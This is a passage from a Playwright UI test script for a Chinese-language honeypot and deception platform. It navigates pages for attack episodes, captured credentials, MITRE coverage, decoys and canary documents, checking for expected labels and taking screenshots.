  await page.locator('.episode-kpi-strip').waitFor();
  await page.getByText('203.0.113.55').first().waitFor();
  await page.getByText('WebShell→RCE').first().waitFor();
  await page.getByText('WebShell→C2').first().waitFor();
  await snap('attack-episodes');
  await snapVerify('episodes');

  // 28. credentials
  await page.goto(`${base}/credentials`);
  await page.getByText('Admin@2026!').first().waitFor();
  await page.getByText('128').first().waitFor();
  await snap('credentials');

  // 29. reports
  await page.goto(`${base}/reports`);
  await page.locator('.reports-kpi-grid').waitFor();
  await page.getByText('较上周').first().waitFor();
  await page.getByText('告警级别分布').first().waitFor();
  await page.getByText('攻击事件阶段分布').first().waitFor();
  await page.getByText('被攻击服务分布').first().waitFor();
  await snap('reports');

  await page.goto(`${base}/alerts?tab=mitre`);
  await page.getByText('TA0043').first().waitFor();
  await page.getByText('TA0040').first().waitFor();
  await page.getByText('仅看已命中/已覆盖').first().waitFor();
  await snapVerify('mitre-matrix');

  await page.getByText('T1190').first().click();
  await page.waitForURL('**/detection-rules?mitre=T1190');
  await page.getByText('内置高信号').first().waitFor();
  await page.getByText('85').first().waitFor();
  await snapVerify('detection-rules-mitre');

  await page.goto(`${base}/intel?tab=dossiers`);
  await page.getByText('已确认关联').first().waitFor();
  await page.getByText('203.0.113.55').first().waitFor();
  await page.getByText('入侵→外传').first().waitFor();
  await snapVerify('dossiers');

  await page.goto(`${base}/steering?tab=response`);
  await page.getByText('203.0.113.55').first().waitFor();
  await snapVerify('response');

  await page.goto(`${base}/ai`);
  await page.getByText('MCP 状态').first().waitFor();
  await page.getByText('MCP 访问令牌').first().waitFor();
  await snapVerify('ai-mcp');

  await page.goto(`${base}/pots?view=scenarios`);
  await page.getByText('边界 Web 诱捕').first().waitFor();
  await page.getByRole('button', { name: /场景模板/ }).click();
  await page.getByText('AI 大模型推理与编排诱捕栈').first().waitFor();
  await snapVerify('pots-scenarios');

  await page.goto(`${base}/services`);
  await page.getByText('Ollama LLM API').first().waitFor();
  await page.locator('tr').filter({ hasText: 'Ollama LLM API' }).getByRole('button', { name: '详情' }).click();
  await page.getByText('启动参数 (').first().waitFor();
  await snapVerify('services-enterprise');

  await page.goto(`${base}/decoys`);
  await page.getByText('诱饵模板库').first().waitFor();
  await page.getByText('AWS CLI Credentials').first().waitFor();
  await snapVerify('decoys-templates');

  await page.goto(`${base}/decoys?tab=canary`);
  await page.getByRole('button', { name: '.docx' }).first().waitFor();
  await snapVerify('canary-docx');

  // Verify dark mode contrast and clean rendering on /dashboard
  await page.goto(`${base}/dashboard`);
  await page.getByRole('button', { name: '切换主题' }).click();
  await page.locator('html[data-theme="dark"]').waitFor();
  await snapVerify('dashboard-dark');
  await page.getByRole('button', { name: '切换主题' }).click();
  await page.locator('html[data-theme="light"]').waitFor();

  assert.deepEqual(errors, []);

  // 30. web-persona-portal (Authentic Production Web Honeypot Portals: RuoYi & Sangfor SSL VPN side-by-side)
  inThirdPartyPersonaShowcase = true;
  await page.goto(`${base}/__web_persona_portal`);
  await page.getByText('内置 Web 诱捕门户 · 原始响应头与静态资源还原').waitFor();
  await page.waitForTimeout(650);
  await snap('web-persona-portal');

  assert.deepEqual(errors, []);
  console.log('SUCCESS: All 30 Retina 2880x1800 PNGs captured and chunk-sanitized.');
} finally {
  await browser.close();
  await server.close();
}
